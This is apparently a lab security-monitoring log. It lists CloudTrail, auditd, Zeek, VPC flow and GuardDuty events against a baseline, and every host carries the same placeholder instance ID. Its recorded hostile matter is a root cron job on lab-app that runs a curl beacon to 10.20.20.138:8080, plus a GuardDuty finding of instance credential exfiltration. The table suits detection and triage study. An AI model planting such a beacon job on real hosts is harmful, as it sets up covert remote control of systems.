| 03:16:43 | lab-nat | cloudtrail | role:lab-server | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:16:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:GetLogEvents ×3 | logs | never seen in baseline |
| 03:16:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeLogStreams | logs | never seen in baseline |
| 03:17:01 | lab-data | auditd | lab-data/root | exec:run-parts | run-parts --report /etc/cron.hourly | seen 4x in 4h of baseline |
| 03:17:01 | lab-app | auditd | lab-app/root | exec:run-parts | run-parts --report /etc/cron.hourly | seen 4x in 4h of baseline |
| 03:17:38 | lab-nat | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:18:59 | lab-app | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:20:01 | lab-app | auditd | lab-app/root | audit_syscall:cron ×2 | cron | seen 15x in 4h of baseline |
| 03:20:01 | lab-app | auditd | lab-app/root | exec:curl | curl -s http://10.20.20.138:8080/beacon | never seen in baseline |
| 03:20:01 | lab-app | zeek_conn |  | conn:tcp ×2 | 10.20.20.138:8080 sent=?B | never seen in baseline |
| 03:20:14 | lab-data | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:20:22 | lab-app | auditd |  | exec:sh | sh -c -- | seen 3x in 4h of baseline |
| 03:20:52 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:60572/6 (365 bytes) | never seen in baseline |
| 03:20:52 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:8080/6 (354 bytes) | never seen in baseline |
| 03:20:52 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:60572/6 (365 bytes) | never seen in baseline |
| 03:20:52 | lab-data | vpcflow |  | flow:ACCEPT ×2 | 10.20.20.138:8080/6 (354 bytes) | never seen in baseline |
| 03:21:00 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:60572/6 (365 bytes) | never seen in baseline |
| 03:21:00 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:8080/6 (354 bytes) | never seen in baseline |
| 03:21:00 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:60572/6 (365 bytes) | never seen in baseline |
| 03:21:25 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:21:43 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeFlowLogs | ec2 | never seen in baseline |
| 03:21:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeLogStreams | logs | never seen in baseline |
| 03:21:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:GetLogEvents | logs | never seen in baseline |
| 03:21:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeLogStreams | logs | never seen in baseline |
| 03:21:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:GetLogEvents | logs | never seen in baseline |
| 03:21:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:GetCallerIdentity | sts | never seen in baseline |
| 03:22:20 | lab-app | guardduty | role:lab-server | guardduty:UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS | severity 8 | GuardDuty finding |
| 03:22:38 | lab-nat | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:22:41 | lab-app | auditd |  | exec:fwupdmgr | /usr/bin/fwupdmgr refresh | seen 3x in 4h of baseline |
| 03:22:41 | lab-app | auditd | lab-app/root | exec:kmod | /sbin/modprobe -abq sd_mod | seen 1x in 4h of baseline |
| 03:22:41 | lab-app | auditd |  | audit_bpf:? |  | seen 8x in 4h of baseline |
| 03:22:41 | lab-app | auditd | lab-app/root | exec:fwupd | /usr/libexec/fwupd/fwupd | seen 1x in 4h of baseline |
| 03:22:41 | lab-app | auditd | lab-app/root | exec:probe-bcache | /usr/lib/udev/probe-bcache -o udev /dev/nvme0n1p14 | seen 1x in 4h of baseline |
| 03:23:59 | lab-app | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:25:14 | lab-data | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:26:15 | lab-nat | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:26:15 | lab-data | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:26:18 | lab-app | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:26:19 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:26:21 | lab-data | cloudtrail | role:lab-server | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:26:22 | lab-nat | cloudtrail | role:lab-server | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:26:25 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:26:32 | lab-app | cloudtrail | role:lab-server | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:26:42 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeFlowLogs | ec2 | never seen in baseline |
| 03:26:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:GetCallerIdentity | sts | never seen in baseline |
| 03:26:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeLogStreams | logs | never seen in baseline |
| 03:26:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:GetLogEvents ×3 | logs | never seen in baseline |
| 03:26:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeLogStreams | logs | never seen in baseline |
| 03:26:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:GetLogEvents | logs | never seen in baseline |
| 03:26:49 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:27:38 | lab-nat | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:27:41 | lab-app | auditd |  | audit_bpf:? |  | seen 8x in 4h of baseline |
| 03:28:59 | lab-app | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:30:01 | lab-app | auditd | lab-app/root | audit_syscall:cron | cron | seen 15x in 4h of baseline |
| 03:30:01 | lab-app | auditd | lab-app/root | exec:curl | curl -s http://10.20.20.138:8080/beacon | never seen in baseline |
| 03:30:01 | lab-app | zeek_conn |  | conn:tcp ×2 | 10.20.20.138:8080 sent=?B | never seen in baseline |
| 03:30:14 | lab-data | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
